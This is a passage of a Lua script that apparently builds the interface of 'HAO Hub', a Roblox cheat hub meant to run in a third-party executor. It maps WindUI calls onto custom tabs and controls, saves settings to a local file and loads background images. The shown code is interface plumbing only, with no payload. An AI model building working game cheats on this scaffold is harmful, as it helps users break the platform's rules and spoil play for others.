    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        if mDragging then return end
        mDragging = true
        mFinger = input
        mStartPos = input.Position
        mStartOffset = main.Position
    end
end)
UIS.InputChanged:Connect(function(input)
    if not mDragging or input ~= mFinger then return end
    if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
    local d = input.Position - mStartPos
    main.Position = UDim2.new(mStartOffset.X.Scale, mStartOffset.X.Offset + d.X, mStartOffset.Y.Scale, mStartOffset.Y.Offset + d.Y)
end)
UIS.InputEnded:Connect(function(input)
    if not mDragging or input ~= mFinger then return end
    mDragging = false
    mFinger = nil
end)

--[[===========================================================================
  WindUI -> HAO Hub 原生适配层
  窗口侧边栏 / Tab / 全部控件 均由 HAO Hub 库的视觉体系渲染。
  本层拼在 DC 库末尾（同一局部作用域），直接复用其 cfg/round/notify/sg/content。
  业务源码一行不改，只把 WindUI 链式调用翻译成 DC 原生控件。
===========================================================================]]

-- ---------- 侧边栏升级为可滚动（DC 有 21 个 Tab，DC 原版侧栏不可滚动）----------
local sideScroll = Instance.new("ScrollingFrame", main)
sideScroll.Name = "DCSideScroll"
sideScroll.Size = side.Size
sideScroll.Position = side.Position
sideScroll.BackgroundColor3 = cfg.card
sideScroll.BorderSizePixel = 0
sideScroll.ZIndex = 3
sideScroll.Active = true
sideScroll.ScrollBarThickness = 2
sideScroll.ScrollBarImageColor3 = cfg.accent
sideScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
sideScroll.ElasticBehavior = Enum.ElasticBehavior.Always
round(sideScroll, 12)
-- 只搬布局容器；DC 原版的示例按钮(主要/功能)必须丢弃，否则会混进功能分类里重复出现
for _, ch in ipairs(side:GetChildren()) do
    if ch:IsA("UIListLayout") then
        ch.Parent = sideScroll
    elseif ch:IsA("TextButton") then
        ch.Visible = false
        ch:Destroy()
    end
end
side.Visible = false
-- 搬运完成后再取布局容器并挂同步，顺序不能颠倒
local sideScrollList = sideScroll:FindFirstChildOfClass("UIListLayout")
if sideScrollList then
    sideScrollList:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
        sideScroll.CanvasSize = UDim2.new(0, 0, 0, sideScrollList.AbsoluteContentSize.Y + 6)
    end)
end

local UIS2 = UIS
local Tween2 = TweenService

local function sfn(f) return type(f) == "function" and f or function() end end
local function dummyElem()
    local e = {}
    local function nop() end
    e.Destroy = nop; e.SetValue = nop; e.SetOptions = nop; e.SetValues = nop
    e.SetTitle = nop; e.SetDesc = nop; e.SetText = nop; e.OnChanged = nop
    e.AddButton = function() return dummyElem() end
    e.AddColorPicker = function() return dummyElem() end
    e.AddKeyPicker = function() return dummyElem() end
    e.SetCaption = nop; e.SetImage = nop
    return e
end
local function ghostTab()
    local g = {}
    local function nop() return dummyElem() end
    g.Toggle = nop; g.Dropdown = nop; g.Slider = nop; g.Input = nop
    g.Button = nop; g.Paragraph = nop; g.Keybind = nop; g.Divider = nop
    g.ColorPicker = nop; g.Label = nop; g.Tab = nop; g.Section = nop
    g.SetValue = function() end; g.Destroy = function() end
    return g
end

local ICON_ALIAS = { cnm = "circle-help", cnmd = "circle-help" }
local function mapIcon(v)
    if type(v) ~= "string" then return v end
    if ICON_ALIAS[v] then return ICON_ALIAS[v] end
    if v:match("^lucide:") then return v:gsub("^lucide:", "") end
    return v
end

local function mkRow(parent, h)
    local f = Instance.new("Frame", parent)
    f.Size = UDim2.new(1, -12, 0, h or 30)
    f.BackgroundColor3 = Color3.fromRGB(32, 32, 48)
    f.BorderSizePixel = 0
    f.ZIndex = 5
    round(f, 8)
    return f
end
local function mkLabel(parent, text, wOff, pos, sz)
    local l = Instance.new("TextLabel", parent)
    l.Size = UDim2.new(1, wOff or -52, 1, 0)
    if pos then l.Position = pos end
    l.BackgroundTransparency = 1
    l.Text = tostring(text or "")
    l.TextColor3 = cfg.text
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.Font = Enum.Font.Gotham
    l.TextSize = sz or 10
    l.ZIndex = 6
    return l
end

-- ---------- Tab 门面：所有控件挂在自己的 page 上 ----------
local function makeTabFacade(page, title)
    local T = { _page = page, _title = title }

    function T:Toggle(info)
        info = type(info) == "table" and info or {}
        local def = info.Value
        if def == nil then def = info.Default end
        if def == nil then def = false end
        local on = def and true or false
        local frame = mkRow(page, 30)
        mkLabel(frame, info.Title or info.Text or "", -52)
        local sw = Instance.new("TextButton", frame)
        sw.Size = UDim2.new(0, 34, 0, 16)
        sw.Position = UDim2.new(1, -40, 0.5, -8)
        sw.BackgroundColor3 = on and cfg.accent or Color3.fromRGB(60, 60, 82)
        sw.Text = ""; sw.AutoButtonColor = false; sw.Active = true; sw.ZIndex = 7
        round(sw, 8)
        local dot = Instance.new("Frame", sw)
        dot.Size = UDim2.new(0, 12, 0, 12)
        dot.Position = on and UDim2.new(1, -14, 0.5, -6) or UDim2.new(0, 2, 0.5, -6)
        dot.BackgroundColor3 = Color3.fromRGB(215, 215, 230); dot.ZIndex = 8
        round(dot, 6)
        local obj = {}
        local function apply(anim)
            local target = on and UDim2.new(1, -14, 0.5, -6) or UDim2.new(0, 2, 0.5, -6)
            if anim then
                pcall(function()
                    Tween2:Create(dot, TweenInfo.new(0.15, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), { Position = target }):Play()
                end)
            else
                dot.Position = target
            end
            sw.BackgroundColor3 = on and cfg.accent or Color3.fromRGB(60, 60, 82)
        end
        apply(false)
        sw.MouseButton1Click:Connect(function()
            on = not on
            apply(true)
            notify(tostring(info.Title or "") .. (on and " 开启成功" or " 关闭成功"), on)
            pcall(function() sfn(info.Callback)(on) end)
        end)
        function obj:SetValue(v) on = v and true or false; apply(false) end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:Dropdown(info)
        info = type(info) == "table" and info or {}
        local values = {}
        local srcv = info.Values or info.Options or {}
        for i, v in ipairs(srcv) do values[i] = tostring(v) end
        local def = info.Value
        if def == nil then def = info.Default end
        local cur = def ~= nil and tostring(def) or (values[1] or "")
        local frame = mkRow(page, 30)
        mkLabel(frame, info.Title or info.Text or "", -52)
        local sel = Instance.new("TextButton", frame)
        sel.Size = UDim2.new(0, 42, 0, 20)
        sel.Position = UDim2.new(1, -48, 0.5, -10)
        sel.BackgroundColor3 = Color3.fromRGB(42, 42, 60)
        sel.Text = cur .. " ▼"
        sel.TextColor3 = cfg.text; sel.TextSize = 9; sel.Font = Enum.Font.Gotham
        sel.AutoButtonColor = false; sel.ZIndex = 7
        round(sel, 6)
        local listFrame = nil
        local function closeList()
            if listFrame then listFrame:Destroy(); listFrame = nil end
        end
        local function rebuild()
            closeList()
            local ap, as = sel.AbsolutePosition, sel.AbsoluteSize
            local hh = math.min(#values * 22 + 6, 240)
            listFrame = Instance.new("Frame", sg)
            listFrame.Size = UDim2.new(0, math.max(120, as.X + 40), 0, hh)
            listFrame.Position = UDim2.fromOffset(ap.X - 78, ap.Y + as.Y + 2)
            listFrame.BackgroundColor3 = cfg.card
            listFrame.BorderSizePixel = 0
            listFrame.ZIndex = 100
            listFrame.Active = true
            round(listFrame, 6)
            local ll = Instance.new("UIListLayout", listFrame)
            ll.Padding = UDim.new(0, 2)
            for _, v in ipairs(values) do
                local b = Instance.new("TextButton", listFrame)
                b.Size = UDim2.new(1, -6, 0, 20)
                b.BackgroundColor3 = (v == cur) and cfg.accent or Color3.fromRGB(40, 40, 58)
                b.Text = v; b.TextColor3 = cfg.text; b.TextSize = 9
                b.Font = Enum.Font.Gotham; b.ZIndex = 101
                round(b, 5)
                b.MouseButton1Click:Connect(function()
                    cur = v
                    sel.Text = cur .. " ▼"
                    closeList()
                    pcall(function() sfn(info.Callback)(cur) end)
                end)
            end
        end
        sel.MouseButton1Click:Connect(function()
            if listFrame then closeList() else rebuild() end
        end)
        local obj = {}
        function obj:SetOptions(vs)
            values = {}
            for i, v in ipairs(vs or {}) do values[i] = tostring(v) end
            cur = values[1] or ""
            sel.Text = cur .. " ▼"
            closeList()
        end
        function obj:SetValues(vs) self:SetOptions(vs) end
        function obj:SetValue(v)
            cur = tostring(v)
            sel.Text = cur .. " ▼"
            closeList()
            pcall(function() sfn(info.Callback)(cur) end)
        end
        function obj:Destroy() closeList(); frame:Destroy() end
        return obj
    end

    function T:Slider(info)
        info = type(info) == "table" and info or {}
        local vv = type(info.Value) == "table" and info.Value or {}
        local min = vv.Min or info.Min or 0
        local max = vv.Max or info.Max or 100
        local def = vv.Default
        if def == nil then def = info.Default end
        if def == nil then def = info.DefaultValue end
        if def == nil then def = min end
        if max == min then max = min + 1 end
        local frame = mkRow(page, 38)
        local label = mkLabel(frame, "", -14, UDim2.fromOffset(8, 2), 9)
        label.Size = UDim2.new(1, -14, 0, 14)
        local function fmt(x) return tostring(info.Title or info.Text or "") .. " : " .. string.format("%.2f", x) end
        label.Text = fmt(def)
        local track = Instance.new("Frame", frame)
        track.Size = UDim2.new(1, -18, 0, 5)
        track.Position = UDim2.fromOffset(9, 22)
        track.BackgroundColor3 = Color3.fromRGB(60, 60, 82); track.ZIndex = 6; track.Active = true
        round(track, 2)
        local fill = Instance.new("Frame", track)
        fill.Size = UDim2.new(math.clamp((def - min) / (max - min), 0, 1), 0, 1, 0)
        fill.BackgroundColor3 = cfg.accent; fill.ZIndex = 7
        round(fill, 2)
        local handle = Instance.new("Frame", fill)
        handle.Size = UDim2.new(0, 10, 0, 10)
        handle.Position = UDim2.new(1, -5, 0.5, -5)
        handle.BackgroundColor3 = Color3.new(1, 1, 1); handle.ZIndex = 8
        round(handle, 5)
        local cur = def
        local dragging = false
        local function setX(x)
            local abs = track.AbsolutePosition.X
            local sz = track.AbsoluteSize.X
            if sz <= 0 then return end
            local p = math.clamp((x - abs) / sz, 0, 1)
            fill.Size = UDim2.new(p, 0, 1, 0)
            cur = min + (max - min) * p
            label.Text = fmt(cur)
            pcall(function() sfn(info.Callback)(cur) end)
        end
        track.InputBegan:Connect(function(inp)
            if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then
                dragging = true; setX(inp.Position.X)
            end
        end)
        UIS2.InputChanged:Connect(function(inp)
            if dragging and (inp.UserInputType == Enum.UserInputType.MouseMovement or inp.UserInputType == Enum.UserInputType.Touch) then
                setX(inp.Position.X)
            end
        end)
        UIS2.InputEnded:Connect(function(inp)
            if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then
                dragging = false
            end
        end)
        local obj = {}
        function obj:SetValue(x)
            cur = x
            fill.Size = UDim2.new(math.clamp((x - min) / (max - min), 0, 1), 0, 1, 0)
            label.Text = fmt(x)
        end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:Input(info)
        info = type(info) == "table" and info or {}
        local def = info.Value
        if def == nil then def = info.Default end
        local frame = mkRow(page, 30)
        mkLabel(frame, info.Title or info.Text or "", -92)
        local tb = Instance.new("TextBox", frame)
        tb.Size = UDim2.new(0, 86, 0, 20)
        tb.Position = UDim2.new(1, -90, 0.5, -10)
        tb.BackgroundColor3 = Color3.fromRGB(42, 42, 60)
        tb.Text = tostring(def or "")
        tb.PlaceholderText = tostring(info.PlaceholderText or info.Placeholder or "")
        tb.TextColor3 = cfg.text; tb.TextSize = 9; tb.Font = Enum.Font.Gotham; tb.ZIndex = 7
        tb.ClearTextOnFocus = info.ClearTextOnFocus == true
        round(tb, 6)
        tb.FocusLost:Connect(function() pcall(function() sfn(info.Callback)(tb.Text) end) end)
        local obj = {}
        function obj:SetValue(s) tb.Text = tostring(s or "") end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:Button(info)
        info = type(info) == "table" and info or {}
        local btn = Instance.new("TextButton", page)
        btn.Size = UDim2.new(1, -12, 0, 26)
        btn.BackgroundColor3 = Color3.fromRGB(42, 42, 60)
        btn.Text = tostring(info.Title or info.Text or "")
        btn.TextColor3 = cfg.text; btn.Font = Enum.Font.Gotham; btn.TextSize = 10
        btn.AutoButtonColor = false; btn.Active = true; btn.ZIndex = 6
        round(btn, 8)
        btn.MouseButton1Click:Connect(function()
            notify(tostring(info.Title or "") .. " 执行成功", true)
            pcall(function() sfn(info.Callback or info.Func)() end)
        end)
        local obj = {}
        function obj:SetTitle(s) btn.Text = tostring(s) end
        function obj:Destroy() btn:Destroy() end
        return obj
    end

    function T:Paragraph(info)
        info = type(info) == "table" and info or {}
        local title = tostring(info.Title or info.Text or "")
        local desc = tostring(info.Desc or info.Description or "")
        local frame = mkRow(page, desc ~= "" and 54 or 30)
        local l = mkLabel(frame, title .. (desc ~= "" and ("\n" .. desc) or ""), -16, UDim2.fromOffset(8, 0), 10)
        local obj = {}
        local function refresh() l.Text = title .. (desc ~= "" and ("\n" .. desc) or "") end
        function obj:SetTitle(s) title = tostring(s or ""); refresh() end
        function obj:SetDesc(s) desc = tostring(s or ""); refresh() end
        function obj:SetValue(s) desc = tostring(s or ""); refresh() end
        function obj:SetText(s) desc = tostring(s or ""); refresh() end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:Label(info)
        info = type(info) == "table" and info or { Text = tostring(info) }
        local frame = mkRow(page, 28)
        mkLabel(frame, info.Title or info.Text or "", -16, UDim2.fromOffset(8, 0), 10)
        return dummyElem()
    end

    function T:Keybind(info)
        info = type(info) == "table" and info or {}
        local frame = mkRow(page, 30)
        mkLabel(frame, info.Title or info.Text or "按键", -92)
        local cur = tostring(info.Value or info.Default or "RightShift")
        local btn = Instance.new("TextButton", frame)
        btn.Size = UDim2.new(0, 86, 0, 20)
        btn.Position = UDim2.new(1, -90, 0.5, -10)
        btn.BackgroundColor3 = Color3.fromRGB(42, 42, 60)
        btn.Text = cur; btn.TextColor3 = cfg.text; btn.TextSize = 9
        btn.Font = Enum.Font.Gotham; btn.ZIndex = 7; round(btn, 6)
        local listening, conn = false, nil
        btn.MouseButton1Click:Connect(function()
            if listening then return end
            listening = true; btn.Text = "[按键...]"
            conn = UIS2.InputBegan:Connect(function(inp)
                if not listening then return end
                local k = inp.KeyCode
                if k and k ~= Enum.KeyCode.Unknown then
                    cur = k.Name; btn.Text = cur; listening = false
                    if conn then pcall(function() conn:Disconnect() end) end
                    pcall(function() sfn(info.Callback)(cur) end)
                end
            end)
        end)
        local obj = {}
        function obj:SetValue(s) cur = tostring(s); btn.Text = cur end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:ColorPicker(info)
        info = type(info) == "table" and info or {}
        local frame = mkRow(page, 30)
        mkLabel(frame, info.Title or info.Text or "", -52)
        local sw = Instance.new("Frame", frame)
        sw.Size = UDim2.new(0, 34, 0, 16)
        sw.Position = UDim2.new(1, -40, 0.5, -8)
        sw.BackgroundColor3 = info.Value or info.Default or Color3.new(1, 1, 1)
        sw.ZIndex = 7; round(sw, 6)
        local obj = {}
        function obj:SetValue(c) sw.BackgroundColor3 = c end
        function obj:Destroy() frame:Destroy() end
        return obj
    end

    function T:Divider(info)
        local line = Instance.new("Frame", page)
        line.Size = UDim2.new(1, -12, 0, 1)
        line.BackgroundColor3 = Color3.fromRGB(60, 60, 82)
        line.ZIndex = 5
        return dummyElem()
    end

    function T:Tab(info) return ghostTab() end
    function T:Section(info) return ghostTab() end
    function T:SetValue() end
    function T:Destroy() pcall(function() page:Destroy() end) end
    return T
end

-- ---------- Tab 创建 & 选中 ----------
local myTabs = {}
local currentTabName = nil
local tabSeq = 0
local lastTab = nil

local function selectMyTab(name)
    for n, t in pairs(myTabs) do
        t.page.Visible = (n == name)
        t.btn.BackgroundColor3 = (n == name) and cfg.accent or Color3.fromRGB(36, 36, 54)
        t.btn.TextColor3 = (n == name) and Color3.new(1, 1, 1) or cfg.sub
    end
    -- 隐藏 DC demo 遗留页
    for _, ch in ipairs(content:GetChildren()) do
        if ch:IsA("Frame") then
            local mine = false
            for _, t in pairs(myTabs) do if t.page == ch then mine = true break end end
            if not mine then ch.Visible = false end
        end
    end
    currentTabName = name
    local t = myTabs[name]
    if t then
        local l = t.page:FindFirstChildOfClass("UIListLayout")
        if l then content.CanvasSize = UDim2.new(0, 0, 0, l.AbsoluteContentSize.Y + 12) end
    end
end

local function createTab(win, info)
    info = type(info) == "table" and info or { Title = tostring(info) }
    if info.Title == "" then return ghostTab() end
    tabSeq = tabSeq + 1
    local key = "T" .. tabSeq
    local title = tostring(info.Title or info.Name or "Tab")
    local btn = Instance.new("TextButton", sideScroll)
    btn.Size = UDim2.new(1, -10, 0, 24)
    btn.BackgroundColor3 = Color3.fromRGB(36, 36, 54)
    btn.Text = title
    btn.TextColor3 = cfg.sub; btn.Font = Enum.Font.Gotham; btn.TextSize = 10
    btn.AutoButtonColor = false; btn.Active = true; btn.ZIndex = 6
    btn.LayoutOrder = tabSeq
    round(btn, 7)
    local page = Instance.new("Frame", content)
    page.Size = UDim2.new(1, -8, 0, 0)
    page.BackgroundTransparency = 1
    page.Visible = false
    page.Active = true; page.ZIndex = 5
    local pl = Instance.new("UIListLayout", page)
    pl.Padding = UDim.new(0, 6)
    pl.HorizontalAlignment = Enum.HorizontalAlignment.Center
    pl:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
        page.Size = UDim2.new(1, -8, 0, pl.AbsoluteContentSize.Y + 4)
        if page.Visible then content.CanvasSize = UDim2.new(0, 0, 0, pl.AbsoluteContentSize.Y + 12) end
    end)
    myTabs[key] = { btn = btn, page = page }
    if sideScrollList then
        sideScroll.CanvasSize = UDim2.new(0, 0, 0, sideScrollList.AbsoluteContentSize.Y + 6)
    end
    btn.MouseButton1Click:Connect(function() selectMyTab(key) end)
    local T = makeTabFacade(page, title)
    if currentTabName == nil then selectMyTab(key) end
    lastTab = T
    return T
end

-- ---------- Section 门面：Section 内只放 Tab ----------
local function makeSectionFacade(win, info)
    local S = {}
    function S:Tab(tabInfo)
        if type(tabInfo) == "table" and tabInfo.Title == "" then return ghostTab() end
        return createTab(win, tabInfo)
    end
    local function ghost() return ghostTab() end
    S.Toggle = ghost; S.Dropdown = ghost; S.Slider = ghost; S.Input = ghost
    S.Button = ghost; S.Paragraph = ghost; S.Keybind = ghost; S.Divider = ghost
    S.ColorPicker = ghost; S.Label = ghost
    return S
end

-- ---------- Window 门面 ----------
local function wrapWindow()
    local W = {}
    local dummyMain = Instance.new("Frame")
    dummyMain.Name = "Main"
    W.UIElements = { Main = dummyMain }
    W.Parent = sg
    W.Open = function() end
    W.Close = function() end
    W.Unload = function() end
    W.Destroy = function() end
    function W:ToggleCustomCursor(v) end
    function W:SetDPIScale(v) end
    function W:SetToggleKey(key) end
    function W:Tag(info) return dummyElem() end
    function W:EditOpenButton(info) end
    function W:OnDestroy(cb) end
    function W:OnClose(cb) end
    function W:Tab(info)
        if type(info) == "table" and info.Title == "" then return ghostTab() end
        return createTab(W, info)
    end
    function W:Section(info) return makeSectionFacade(W, info) end
    -- 原 WindUI 导出全局 Window，业务大量使用 Window:Tag / Window.Open
    getgenv().Window = W
    if _G then _G.Window = W end
    return W
end

-- ---------- 全局 WindUI 门面 ----------
local WindUI = {}
function WindUI:CreateWindow(opts)
    opts = type(opts) == "table" and opts or {}
    pcall(function() title.Text = tostring(opts.Title or "HAO Hub") .. " " .. tostring(opts.Version or "") end)
    return wrapWindow()
end

local function notifyDispatch(a, b)
    local info = a
    if info == WindUI then info = b end
    if type(info) ~= "table" then info = { Content = tostring(info) } end
    notify(tostring(info.Content or info.Description or info.Title or ""), true)
end
WindUI.Notify = notifyDispatch
WindUI.GetThemes = function()
    return { Dark = { Text = nil, Placeholder = nil, Button = nil, TabTitle = nil } }
end
WindUI.SetTheme = function(_, name) end
WindUI.SetNotifySide = function(_, side) end
WindUI.Popup = function(_, info)
    info = type(info) == "table" and info or {}
    notify(tostring(info.Content or info.Title or ""), true)
    local btns = info.Buttons or {}
    if btns[1] and type(btns[1].Callback) == "function" then btns[1].Callback() end
end

for _, m in ipairs({ "Toggle", "Dropdown", "Input", "Divider", "Slider", "Button", "Paragraph", "Keybind" }) do
    WindUI[m] = function(_, info)
        if lastTab and type(lastTab[m]) == "function" then return lastTab[m](lastTab, info) end
        return dummyElem()
    end
end

getgenv().Library = { notify = notify, cfg = cfg }



local Players             = game:GetService("Players")
local UserInputService    = game:GetService("UserInputService")
local VirtualInputManager = game:GetService("VirtualInputManager")
local LocalPlayer         = Players.LocalPlayer
local HttpService         = game:GetService("HttpService")
local mainWindow              = nil
local isWindowOpen            = false
local selectedColor           = nil
local isRainbow               = false
local rainbowConnection       = nil
local borderRainbowConnection = nil
local isBorderRainbow         = true
local BORDER_SPEED            = 1.5
local borderEnabled           = false
local SETTINGS_FILE = "DCHub_Settings.txt"

local function loadSettings()
    local default = { randomBg = true, borderColor = nil, isBorderRainbow = true, borderEnabled = false }
    local success, data = pcall(function()
        return readfile(SETTINGS_FILE)
    end)
    if success and data then
        local decoded = HttpService:JSONDecode(data)
        return decoded
    end
    return default
end

local function saveSettings(settings)
    local data = HttpService:JSONEncode(settings)
    pcall(function()
        writefile(SETTINGS_FILE, data)
    end)
end

local settings = loadSettings()
isBorderRainbow = settings.isBorderRainbow or true
borderEnabled = settings.borderEnabled or false
local backgroundImages = {
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/1.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/2.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/3.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/4.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/5.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/6.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/7.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/8.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/9.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/10.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/11.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/12.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/13.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/14.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/15.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/16.jpg", weight = 1},
    {url = "https://raw.githubusercontent.com/xiaopi77/xiaopi77/refs/heads/main/Image_1787322992460.jpg", weight = 1},
}

local function getRandomBackground()
    if #backgroundImages == 0 or not settings.randomBg then return "" end
    local totalWeight = 0
    for _, item in ipairs(backgroundImages) do totalWeight = totalWeight + item.weight end
    local rand = math.random() * totalWeight
    for _, item in ipairs(backgroundImages) do
        rand = rand - item.weight
        if rand <= 0 then return item.url end
    end
    return backgroundImages[1].url
end

local function applyBorderColor(color, isRainbowMode)
    local mainFrame = mainWindow and mainWindow.UIElements and mainWindow.UIElements.Main
    if not mainFrame then return end
    local stroke = mainFrame:FindFirstChild("MainBorder")
    if not stroke then return end
    local gradient = stroke:FindFirstChild("BorderGradient")
    if not gradient then return end
    stroke.Enabled = borderEnabled
    if isRainbowMode then
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        gradient.Color = ColorSequence.new({
            ColorSequenceKeypoint.new(0, Color3.fromHex("FF0000")),
            ColorSequenceKeypoint.new(0.16, Color3.fromHex("FFA500")),
            ColorSequenceKeypoint.new(0.33, Color3.fromHex("FFFF00")),
            ColorSequenceKeypoint.new(0.5, Color3.fromHex("00FF00")),
            ColorSequenceKeypoint.new(0.66, Color3.fromHex("0000FF")),
            ColorSequenceKeypoint.new(0.83, Color3.fromHex("4B0082")),
            ColorSequenceKeypoint.new(1, Color3.fromHex("EE82EE"))
        })
        borderRainbowConnection = game:GetService("RunService").Heartbeat:Connect(function()
            if gradient and gradient.Parent then
                gradient.Rotation = (gradient.Rotation + BORDER_SPEED) % 360
            end
        end)

        settings.isBorderRainbow = true
        settings.borderColor = nil
    elseif color then
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        stroke.Color = color
        gradient.Color = ColorSequence.new(color)
        gradient.Rotation = 0
        settings.isBorderRainbow = false
        settings.borderColor = color
    else
        if borderRainbowConnection then
            borderRainbowConnection:Disconnect()
            borderRainbowConnection = nil
        end
        stroke.Color = Color3.new(1, 1, 1)
        gradient.Color = ColorSequence.new(Color3.new(1, 1, 1))
        gradient.Rotation = 0
        settings.isBorderRainbow = false
        settings.borderColor = nil
    end
    settings.borderEnabled = borderEnabled
    saveSettings(settings)
end

function createMainWindow()
    if mainWindow then
        pcall(mainWindow.Destroy, mainWindow)
        mainWindow = nil
    end

    local randomBg = getRandomBackground()
    local opts     = {
    Title = "HAO Hub",
    Icon = "lucide:sparkles",
    Author = "DC Team",
    Folder = "DCHub",
    Size = UDim2.fromOffset(680, 480),
    MinSize = Vector2.new(560, 360),
    MaxSize = Vector2.new(880, 600),
    Transparent = false,
    Theme = nil,
    HideSearchBar = false,
    ScrollBarEnabled = false,
    SideBarWidth = 200,
    Acrylic = false,
    User = { Enabled = false, Anonymous = false },
    Background = randomBg,
    BackgroundImageTransparency = 0.4,
}
    mainWindow = WindUI:CreateWindow(opts)
    isWindowOpen = true
    local Gui = mainWindow.Parent
    if Gui then

        local function applyMarkerFont(obj)
            if obj:IsA("TextLabel") or obj:IsA("TextButton") then
                if obj.Font ~= Enum.Font.Code then
                    obj.Font = Enum.Font.PermanentMarker
                end
            end
        end
        for _, v in ipairs(Gui:GetDescendants()) do applyMarkerFont(v) end
        Gui.DescendantAdded:Connect(applyMarkerFont)
    end

    local TimeTag = mainWindow:Tag({
    Title = "当前时间: 00:00:00",
    Icon = "clock",
    Color = Color3.fromHex("#FFFFFF"),
    Border = true
})
local rainbowGradient = nil

local function setupRainbowText()
    task.wait(0.5)
    if Window and mainWindow.UIElements then
        local mainFrame = mainWindow.UIElements.Main
        if mainFrame then
            local textLabels = {}
            for _, descendant in ipairs(mainFrame:GetDescendants()) do
                if descendant:IsA("TextLabel") and descendant.Visible then
                    table.insert(textLabels, descendant)
                end
            end

            for _, label in ipairs(textLabels) do
                if label.Text and string.find(label.Text, "当前时间") then
                    local oldGradient = label:FindFirstChild("RainbowTextGradient")
                    if oldGradient then oldGradient:Destroy() end
                    rainbowGradient = Instance.new("UIGradient")
                    rainbowGradient.Name = "RainbowTextGradient"
                    rainbowGradient.Color = ColorSequence.new({
                        ColorSequenceKeypoint.new(0, Color3.fromHex("FF0000")),
                        ColorSequenceKeypoint.new(0.16, Color3.fromHex("FFA500")),
                        ColorSequenceKeypoint.new(0.33, Color3.fromHex("FFFF00")),
                        ColorSequenceKeypoint.new(0.5, Color3.fromHex("00FF00")),
                        ColorSequenceKeypoint.new(0.66, Color3.fromHex("0000FF")),
                        ColorSequenceKeypoint.new(0.83, Color3.fromHex("4B0082")),
                        ColorSequenceKeypoint.new(1, Color3.fromHex("EE82EE"))
                    })
                    rainbowGradient.Rotation = 0
                    rainbowGradient.Parent = label
                    label.TextColor3 = Color3.fromHex("#FFFFFF")
                    return
                end
            end
        end
    end

    task.wait(1)
    setupRainbowText()
end

task.spawn(setupRainbowText)
local RunService = game:GetService("RunService")
local lastUpdate = 0
RunService.Heartbeat:Connect(function()
    local now = tick()
    if now - lastUpdate >= 0.1 then
        local bjTime = os.date("!%H:%M:%S", os.time() + 28800)
        TimeTag:SetTitle("当前时间: " .. bjTime)
        lastUpdate = now
    end

    if rainbowGradient and rainbowGradient.Parent then
        rainbowGradient.Rotation = (rainbowGradient.Rotation + 1.5) % 360
    end
end)

local originalOpen = mainWindow.Open
mainWindow.Open = function(...)
    local result = originalOpen(...)
    task.wait(0.5)
    setupRainbowText()
    return result
end

local TimeTag = Window:Tag({
    Title = "DCNB",
    Icon = "",
    Color = Color3.fromHex("#FFFFFF"),
    Border = true
})

local rainbowGradient = nil

local function setupRainbowText()
    wait(0.5)

    if Window and Window.UIElements then
        local mainFrame = Window.UIElements.Main
        if mainFrame then
            local textLabels = {}
            for _, descendant in ipairs(mainFrame:GetDescendants()) do
                if descendant:IsA("TextLabel") and descendant.Visible then
                    table.insert(textLabels, descendant)
                end
            end

            for _, label in ipairs(textLabels) do
                if label.Text and string.find(label.Text, "DCNB") then
                    local oldGradient = label:FindFirstChild("RainbowTextGradient")
                    if oldGradient then oldGradient:Destroy() end

                    rainbowGradient = Instance.new("UIGradient")
                    rainbowGradient.Name = "RainbowTextGradient"
                    rainbowGradient.Color = ColorSequence.new({
                        ColorSequenceKeypoint.new(0, Color3.fromHex("FF0000")),
                        ColorSequenceKeypoint.new(0.16, Color3.fromHex("FFA500")),
                        ColorSequenceKeypoint.new(0.33, Color3.fromHex("FFFF00")),
                        ColorSequenceKeypoint.new(0.5, Color3.fromHex("00FF00")),
                        ColorSequenceKeypoint.new(0.66, Color3.fromHex("0000FF")),
                        ColorSequenceKeypoint.new(0.83, Color3.fromHex("4B0082")),
                        ColorSequenceKeypoint.new(1, Color3.fromHex("EE82EE"))
                    })
                    rainbowGradient.Rotation = 0
                    rainbowGradient.Parent = label
                    label.TextColor3 = Color3.fromHex("#FFFFFF")
                    return
                end
            end
        end
    end

    wait(1)
    setupRainbowText()
end

spawn(setupRainbowText)

local RunService = game:GetService("RunService")

